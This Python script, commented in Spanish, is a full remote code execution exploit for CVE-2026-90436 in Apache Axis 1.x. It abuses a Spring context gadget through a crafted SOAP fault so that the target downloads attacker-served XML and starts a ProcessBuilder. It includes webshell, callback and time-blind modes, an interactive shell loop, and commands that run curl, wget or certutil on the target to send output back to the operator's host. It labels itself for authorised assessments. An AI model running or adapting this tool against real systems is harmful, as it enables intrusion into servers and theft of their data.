#!/usr/bin/env python3
"""PoC de RCE para CVE-2026-90436 (Apache Axis 1.x) — SOLO para evaluaciones autorizadas.

La primitiva: un Axis vulnerable carga la clase nombrada en <exceptionName> (ejecuta su
inicializador estatico) y, si hay <data> de tipo string, la instancia por su constructor(String).
El gadget usado es Spring `ClassPathXmlApplicationContext(String url)` (y como alternativa
`FileSystemXmlApplicationContext`): el objetivo descarga un XML de Spring que tu sirves e
instancia un bean `ProcessBuilder` -> ejecucion de comandos. Mismo patron que CVE-2023-46604.

Requisitos en el objetivo: Axis 1.x vulnerable + un gadget Spring en el classpath + que el
objetivo pueda hacer UNA peticion HTTP saliente hacia --self-host (para traerse el XML).
Comprueba la primitiva antes con cve_2026_90436_check.py.

MODOS DE PRUEBA (--mode):
  webshell  Cada comando escribe su salida en un fichero del arbol web del objetivo y la
            herramienta la recupera por HTTP (estilo webshell). NO hay conexion de vuelta a ti
            salvo la descarga del XML. Requiere --loot-url/--loot-path (ruta web escribible).
  callback  El comando hace un POST con su salida a --self-host (canal de vuelta directo).
  time      Prueba CIEGA por tiempo (ejecuta `sleep N`): mide el retardo de la respuesta.
            No devuelve salida; sirve de si/no cuando no se puede leer nada in-band.
  auto      (defecto) Intenta webshell si se dio --loot-url, si no callback.

  # una comprobacion benigna (id/whoami) por callback
  python3 cve_2026_90436_rce.py https://TARGET/01disd/services/Version --self-host TU_IP:8000

  # webshell interactiva leyendo la salida del propio objetivo
  python3 cve_2026_90436_rce.py https://TARGET/01disd/services/Version --self-host TU_IP:8000 \
      --mode webshell --loot-url https://TARGET/01disd --loot-path /ruta/webapps/01disd --shell

Manten las pruebas benignas y reversibles. --self-host debe ser una IP/puerto tuyos alcanzables
por el objetivo (p. ej. tu VPS).
"""
import argparse, html, http.server, re, shlex, socket, ssl, sys, threading, time
import urllib.error, urllib.request
from pathlib import Path
from urllib.parse import urlsplit, urlunsplit

GADGETS = [
    "org.springframework.context.support.ClassPathXmlApplicationContext",
    "org.springframework.context.support.FileSystemXmlApplicationContext",
]
# XML de Spring vacio (beans valido, sin ProcessBuilder): si el objetivo lo descarga,
# el gadget existe y ejecuta — y de paso confirma la salida hacia --self-host. No lanza nada.
EMPTY_BEANS = (
    '<?xml version="1.0" encoding="UTF-8"?>\n'
    '<beans xmlns="http://www.springframework.org/schema/beans"\n'
    '       xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance"\n'
    '       xsi:schemaLocation="http://www.springframework.org/schema/beans '
    'http://www.springframework.org/schema/beans/spring-beans.xsd"/>\n'
)

FAULT = (
    '<soapenv:Envelope xmlns:soapenv="http://schemas.xmlsoap.org/soap/envelope/"'
    ' xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" xmlns:xsd="http://www.w3.org/2001/XMLSchema">'
    '<soapenv:Body><soapenv:Fault><faultcode>x</faultcode><faultstring>x</faultstring>'
    '<detail><data xsi:type="xsd:string">{data}</data>'
    '<exceptionName>{gadget}</exceptionName></detail>'
    '</soapenv:Fault></soapenv:Body></soapenv:Envelope>'
)
SPRING_XML = (
    '<?xml version="1.0" encoding="UTF-8"?>\n'
    '<beans xmlns="http://www.springframework.org/schema/beans"\n'
    '       xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance"\n'
    '       xsi:schemaLocation="http://www.springframework.org/schema/beans '
    'http://www.springframework.org/schema/beans/spring-beans.xsd">\n'
    '  <bean id="p" class="java.lang.ProcessBuilder" init-method="start">\n'
    '    <constructor-arg><list>\n{args}\n    </list></constructor-arg>\n'
    '  </bean>\n</beans>\n'
)


def shell_args(os_name, inner):
    """Devuelve las etiquetas <value> del ProcessBuilder para lanzar `inner` en sh/cmd."""
    if os_name == "windows":
        parts = ["cmd.exe", "/c", inner]
    else:
        parts = ["/bin/sh", "-c", inner]
    return "\n".join(f"      <value>{html.escape(p)}</value>" for p in parts)


def build_inner(os_name, cmd, mode, token, seq, cb_base, loot_path, sleep_s):
    """Comando que se ejecuta EN el objetivo segun el modo. Benigno y reversible."""
    if mode == "time":
        return f"ping -n {sleep_s} 127.0.0.1" if os_name == "windows" else f"sleep {sleep_s}"
    if mode == "webshell":
        # escribe la salida en el arbol web; la recogemos por HTTP. Agrupamos el comando
        # para que el redirect capture TODA la salida aunque lleve ';' o '||', y escribimos
        # a un temporal que renombramos: el .out solo aparece cuando la salida esta completa
        # (evita leerlo a medias).
        if os_name == "windows":
            tmp, final = f"{loot_path}\\.{token}-{seq}.tmp", f"{loot_path}\\{token}-{seq}.out"
            return f'({cmd}) > "{tmp}" 2>&1 & move /y "{tmp}" "{final}" >nul'
        tmp, final = f"{loot_path}/.{token}-{seq}.tmp", f"{loot_path}/{token}-{seq}.out"
        return f"{{ {cmd}; }} > '{tmp}' 2>&1; mv '{tmp}' '{final}'"
    # callback: POST de la salida a nuestro host
    url = f"{cb_base}/cb/{token}-{seq}"
    if os_name == "windows":
        tmp = f"%TEMP%\\{token}-{seq}.txt"
        return (f'{cmd} > "{tmp}" 2>&1 & '
                f'certutil -urlcache -split -f "{url}" "{tmp}" & '
                f'curl -s --data-binary @"{tmp}" "{url}" & del "{tmp}"')
    tmp = f"/tmp/{token}-{seq}.txt"
    return (f"{{ {cmd}; }} > {tmp} 2>&1; "
            f"(curl -s --data-binary @{tmp} {url} || wget -q -O- --post-file={tmp} {url}); "
            f"rm -f {tmp}")


class Listener(http.server.BaseHTTPRequestHandler):
    xml = {}            # path -> bytes
    hits = []
    fetched = set()     # paths del XML que el objetivo ha descargado
    outdir = Path(".")

    def log_message(self, *a):
        pass

    def _serve_xml(self):
        path = urlsplit(self.path).path
        if path in Listener.xml:
            Listener.fetched.add(path)
            self.send_response(200)
            self.send_header("Content-Type", "application/xml")
            self.end_headers()
            self.wfile.write(Listener.xml[path])
            return True
        return False

    def do_GET(self):
        if self._serve_xml():
            return
        path = urlsplit(self.path).path
        if path.startswith("/cb"):
            n = int(self.headers.get("Content-Length") or 0)
            raw = self.rfile.read(n) if n else b""
            Listener.hits.append((time.strftime("%Y-%m-%d %H:%M:%S"), path,
                                  raw.decode("utf-8", "replace")))
            (Listener.outdir / "callback.log").write_text(
                "\n".join(f"{t} {p}\n{d}" for t, p, d in Listener.hits), encoding="utf-8")
            self.send_response(200)
            self.end_headers()
            self.wfile.write(b"ok")
        else:
            self.send_response(404)
            self.end_headers()

    def do_POST(self):
        self.do_GET()


def make_opener(proxy):
    return urllib.request.build_opener(
        urllib.request.HTTPSHandler(context=ssl._create_unverified_context()),
        urllib.request.ProxyHandler({"http": proxy, "https": proxy} if proxy else {}))


def send_fault(opener, url, data, gadget, cookie, timeout):
    body = FAULT.format(data=html.escape(data, quote=True), gadget=gadget)
    headers = {"Content-Type": "text/xml;charset=UTF-8", "SOAPAction": '""', "User-Agent": "axis-poc"}
    if cookie:
        headers["Cookie"] = cookie
    t0 = time.time()
    try:
        try:
            r = opener.open(urllib.request.Request(url, body.encode(), headers), timeout=timeout)
        except urllib.error.HTTPError as e:
            r = e
        with r:
            text = r.read(200000).decode("utf-8", "replace")
            return r.status, text, time.time() - t0, body
    except OSError as e:
        return 0, f"ERROR: {e}", time.time() - t0, body


def fault_string(text):
    m = re.search(r"<faultstring[^>]*>(.*?)</faultstring>", text, re.S)
    return " ".join(html.unescape(m.group(1)).split())[:300] if m else ""


def detect_gadget(opener, url, gadgets, cb_base, self_host, cookie, timeout, token, out, wait):
    """No destructivo: sirve un beans XML VACIO y envia el fault por cada gadget candidato.
    Si el objetivo descarga el XML, ese gadget existe y ejecuta (y hay salida hacia --self-host).
    No instancia ProcessBuilder: no ejecuta comandos."""
    host, port = self_host
    for g in gadgets:
        path = f"/probe-{token}.xml"
        Listener.xml[path] = EMPTY_BEANS.encode()
        Listener.fetched.discard(path)
        data = f"http://{host}:{port}{path}"
        code, text, _, body = send_fault(opener, url, data, g, cookie, timeout)
        (out / "gadget-probe.txt").write_text(
            f"GADGET {g}\n{body}\n\n== {code} ==\n{text}", encoding="utf-8")
        end = time.time() + wait
        while time.time() < end and path not in Listener.fetched:
            time.sleep(0.3)
        if path in Listener.fetched:
            return g, fault_string(text)
    return None, ""


def fetch_loot(opener, loot_url, token, seq, cookie, timeout, tries, delay):
    url = f"{loot_url.rstrip('/')}/{token}-{seq}.out"
    headers = {"User-Agent": "axis-poc"}
    if cookie:
        headers["Cookie"] = cookie
    for _ in range(tries):
        try:
            try:
                r = opener.open(urllib.request.Request(url, headers=headers), timeout=timeout)
            except urllib.error.HTTPError as e:
                r = e
            if getattr(r, "status", 0) == 200:
                with r:
                    return r.read(1_000_000).decode("utf-8", "replace"), url
        except OSError:
            pass
        time.sleep(delay)
    return None, url


def cleanup_loot(ctx):
    """Borra en el objetivo los ficheros de salida que dejo el modo webshell."""
    a = ctx["args"]
    if ctx["mode"] != "webshell":
        return
    patt = f"{a.loot_path}\\{ctx['token']}-*.out" if a.os == "windows" else f"{a.loot_path}/{ctx['token']}-*.out"
    rm = f'del /q "{patt}"' if a.os == "windows" else f"rm -f {patt}"
    inner = build_inner(a.os, rm, "callback", ctx["token"], 9999, ctx["cb_base"], a.loot_path, a.sleep)
    # reutilizamos el canal de ejecucion sin esperar salida
    xml = SPRING_XML.format(args=shell_args(a.os, rm if a.os != "windows" else rm)).encode()
    Listener.xml["/cleanup.xml"] = xml
    data = f"http://{ctx['host']}:{ctx['port']}/cleanup.xml"
    send_fault(ctx["opener"], a.url, data, ctx["gadget"], a.cookie, a.timeout)
    time.sleep(1.5)
    print("[*] Limpieza de ficheros de salida enviada al objetivo.")


def run_command(ctx, cmd, seq):
    """Ejecuta un comando en el modo elegido. Devuelve (ok, salida_o_nota)."""
    a, opener, out = ctx["args"], ctx["opener"], ctx["out"]
    inner = build_inner(a.os, cmd, ctx["mode"], ctx["token"], seq, ctx["cb_base"],
                        a.loot_path, a.sleep)
    xml = SPRING_XML.format(args=shell_args(a.os, inner)).encode()
    xml_path = f"/poc-{seq}.xml"
    Listener.xml[xml_path] = xml
    (out / f"poc-{seq}.xml").write_bytes(xml)
    data = f"http://{ctx['host']}:{ctx['port']}{xml_path}"

    hits_before = len(Listener.hits)
    code, text, dt, body = send_fault(opener, a.url, data, ctx["gadget"], a.cookie, a.timeout)
    (out / f"request-{seq}.xml").write_text(body, encoding="utf-8")
    (out / f"response-{seq}.xml").write_text(f"== {code} ==\n{text}", encoding="utf-8")

    if ctx["mode"] == "time":
        base = ctx["baseline"]
        margin = base + a.sleep * 0.6
        ok = dt >= margin
        return ok, (f"respuesta en {dt:.1f}s (base {base:.1f}s, umbral {margin:.1f}s) -> "
                    + ("EJECUCION CONFIRMADA (retardo observado)" if ok else "sin retardo claro"))
    if ctx["mode"] == "webshell":
        loot, url = fetch_loot(opener, a.loot_url, ctx["token"], seq, a.cookie,
                               a.timeout, int(ctx["wait"] / 0.5) + 1, 0.5)
        if loot is not None:
            (out / f"loot-{seq}.txt").write_text(loot, encoding="utf-8")
            return True, loot.rstrip("\n")
        return False, f"sin salida en {url} (¿ruta --loot-path no escribible/servida, o sin gadget?)"
    # callback
    end = time.time() + ctx["wait"]
    while time.time() < end and len(Listener.hits) == hits_before:
        time.sleep(0.5)
    if len(Listener.hits) > hits_before:
        return True, Listener.hits[-1][2].rstrip("\n")
    return False, "sin callback (¿egress bloqueado hacia --self-host, sin gadget, o parcheado?)"


def label_probe_url(base, label, path_name):
    """Inserta `label` como subdominio mas a la izquierda y añade el path del XML:
    https://x.oastify.com -> https://g0.x.oastify.com/probe-<token>.xml. Asi cada gadget
    deja una etiqueta DNS distinta en Collaborator y sabes cual disparo."""
    s = urlsplit(base if "://" in base else "http://" + base)
    host = s.hostname or ""
    port = f":{s.port}" if s.port else ""
    base_path = s.path.rstrip("/")
    return urlunsplit((s.scheme or "http", f"{label}.{host}{port}", f"{base_path}/{path_name}", "", ""))


def oob_detect(opener, url, gadgets, probe_url, cookie, timeout, token, out):
    """Deteccion OOB: apunta el <data> a un host externo que registra peticiones (Burp
    Collaborator, interactsh...). No autoconfirma: Collaborator devuelve una respuesta fija,
    no tu XML de Spring, asi que el objetivo no instancia nada -> NO se ejecuta ningun comando.
    El operador mira el panel de Collaborator; un hit DNS/HTTP con etiqueta gN prueba que ese
    gadget existe y que hay egress sin auth (primitiva + gadget confirmados)."""
    print("[*] Modo deteccion OOB (--probe-url): no se ejecuta ningun comando.")
    print("    Sondas enviadas (mira las interacciones DNS/HTTP en tu Collaborator):\n")
    for i, g in enumerate(gadgets):
        label = f"g{i}"
        du = label_probe_url(probe_url, label, f"probe-{token}.xml")
        code, text, _, body = send_fault(opener, url, du, g, cookie, timeout)
        (out / f"gadget-probe-{label}.txt").write_text(
            f"GADGET {g}\nDATA-URL {du}\n{body}\n\n== {code} ==\n{text}", encoding="utf-8")
        print(f"    [{label}] {g.rsplit('.', 1)[1]:30s} -> {du}")
    print("\n    Si en Collaborator ves un hit con etiqueta gN, ESE gadget existe y hay egress")
    print("    sin autenticar. Para explotar luego, con host propio que sirva el XML armado:")
    print("      ... --gadget <clase de gN> --self-host IP:PUERTO [--mode webshell|callback]\n")
    print(f"Evidencias: {out.resolve()}")


def main():
    ap = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("url", help="servicio Axis vulnerable, p. ej. https://host/01disd/services/Version")
    ap.add_argument("--self-host", metavar="IP:PUERTO",
                    help="IP:puerto TUYO alcanzable por el objetivo (sirve el XML; recibe el callback)")
    ap.add_argument("--probe-url", metavar="URL",
                    help="[deteccion OOB] URL base de un host que registra peticiones (p.ej. Burp "
                         "Collaborator https://xxx.oastify.com). Envia una sonda por gadget y termina; "
                         "confirmas el hit en el panel de Collaborator. No ejecuta ningun comando")
    ap.add_argument("--mode", choices=["auto", "webshell", "callback", "time"], default="auto")
    ap.add_argument("--shell", action="store_true", help="bucle semi-interactivo (webshell/callback)")
    ap.add_argument("--cmd", help="un comando. Por defecto: prueba benigna (id/whoami + uname)")
    ap.add_argument("--os", choices=["linux", "windows"], default="linux")
    ap.add_argument("--loot-url", help="[webshell] URL base que sirve el arbol web escribible, "
                                       "p. ej. https://host/01disd")
    ap.add_argument("--loot-path", help="[webshell] ruta FS de ese arbol web en el objetivo, "
                                        "p. ej. /opt/tomcat/webapps/01disd")
    ap.add_argument("--no-detect", action="store_true", help="no sondear presencia de Spring")
    ap.add_argument("--gadget", help="forzar clase gadget (si no, autodeteccion)")
    ap.add_argument("--sleep", type=int, default=12, help="[time] segundos de retardo (default 12)")
    ap.add_argument("--wait", type=float, default=15, help="espera de salida/callback por comando")
    ap.add_argument("--proxy", help="proxy HTTP, p. ej. http://127.0.0.1:8080")
    ap.add_argument("--cookie")
    ap.add_argument("--bind", default="0.0.0.0", help="direccion local de escucha (default 0.0.0.0)")
    ap.add_argument("--timeout", type=float, default=25)
    ap.add_argument("--out", help="carpeta de evidencias")
    a = ap.parse_args()

    if urlsplit(a.url).scheme not in ("http", "https"):
        sys.exit("La URL debe empezar por http:// o https://")
    if not a.self_host and not a.probe_url:
        sys.exit("--self-host es obligatorio (salvo deteccion OOB con --probe-url)")
    host = port = None
    if a.self_host:
        try:
            host, port = a.self_host.rsplit(":", 1)
            port = int(port)
        except ValueError:
            sys.exit("--self-host debe ser IP:PUERTO")

    mode = a.mode
    if mode == "auto":
        mode = "webshell" if a.loot_url else "callback"
    if mode == "webshell" and not (a.loot_url and a.loot_path):
        sys.exit("--mode webshell necesita --loot-url y --loot-path")
    if a.cmd and a.shell:
        sys.exit("usa --cmd o --shell, no ambos")

    token = f"PX{int(time.time())}{socket.gethostname()[:6]}"
    out = Path(a.out or f"evidencias_rce_{urlsplit(a.url).hostname}_{time.strftime('%Y%m%d_%H%M%S')}")
    out.mkdir(parents=True, exist_ok=True)
    Listener.outdir = out

    if a.probe_url:
        opener = make_opener(a.proxy)
        gadgets = [a.gadget] if a.gadget else GADGETS
        oob_detect(opener, a.url, gadgets, a.probe_url, a.cookie, a.timeout, token, out)
        return

    httpd = http.server.ThreadingHTTPServer((a.bind, port), Listener)
    threading.Thread(target=httpd.serve_forever, daemon=True).start()
    print(f"[*] Escuchando en {a.bind}:{port}  | modo={mode}  os={a.os}")
    print(f"[*] Evidencias: {out.resolve()}")
    print(f"[*] Token: {token}\n")

    opener = make_opener(a.proxy)

    gadget = a.gadget or GADGETS[0]
    if not a.no_detect and not a.gadget:
        found, fs = detect_gadget(opener, a.url, GADGETS, f"http://{host}:{port}", (host, port),
                                  a.cookie, a.timeout, token, out, min(a.wait, 10))
        if found:
            gadget = found
            print(f"[*] Gadget CONFIRMADO: el objetivo descargo el XML via {found.rsplit('.', 1)[1]}\n")
        else:
            print("[!] Ningun gadget descargo el XML. Puede faltar Spring, estar parcheado, o no\n"
                  "    haber salida hacia --self-host. Continuo con el primer gadget; revisa gadget-probe.txt.\n")

    ctx = {"args": a, "opener": opener, "out": out, "mode": mode, "token": token,
           "host": host, "port": port, "cb_base": f"http://{host}:{port}",
           "gadget": gadget, "wait": a.wait, "baseline": 0.0}

    if mode == "time":
        # linea base de tiempo con un comando inmediato
        _, _, dt, _ = send_fault(opener, a.url, "x", "no.existe.Clase", a.cookie, a.timeout)
        ctx["baseline"] = dt
        print(f"[*] Linea base de tiempo: {dt:.1f}s\n")

    def do(cmd, seq):
        ok, res = run_command(ctx, cmd, seq)
        tag = "OK" if ok else "--"
        print(f"[{tag}] (#{seq}) {cmd}")
        print(res + "\n")
        return ok

    if a.shell:
        if mode == "time":
            sys.exit("--shell no aplica al modo time")
        print("[*] Shell. Escribe comandos ('exit' para salir). La salida vuelve in-band.\n")
        seq = 0
        try:
            while True:
                try:
                    cmd = input("axis$ ").strip()
                except EOFError:
                    break
                if cmd in ("exit", "quit"):
                    break
                if not cmd:
                    continue
                seq += 1
                do(cmd, seq)
        finally:
            httpd.shutdown()
        print(f"\nEvidencias: {out.resolve()}")
        return

    if mode == "time":
        cmd = f"(prueba ciega sleep {a.sleep})"
    elif a.cmd:
        cmd = a.cmd
        print("[!] Comando personalizado: usa solo pruebas benignas y reversibles.\n")
    else:
        cmd = "id || whoami; uname -a" if a.os == "linux" else "whoami & ver"

    ok = do(cmd, 1)
    print("=== RESULTADO: " + ("EJECUCION DE CODIGO CONFIRMADA ===" if ok else "sin confirmacion ==="))
    print(f"Evidencias: {out.resolve()}")
    httpd.shutdown()


if __name__ == "__main__":
    main()
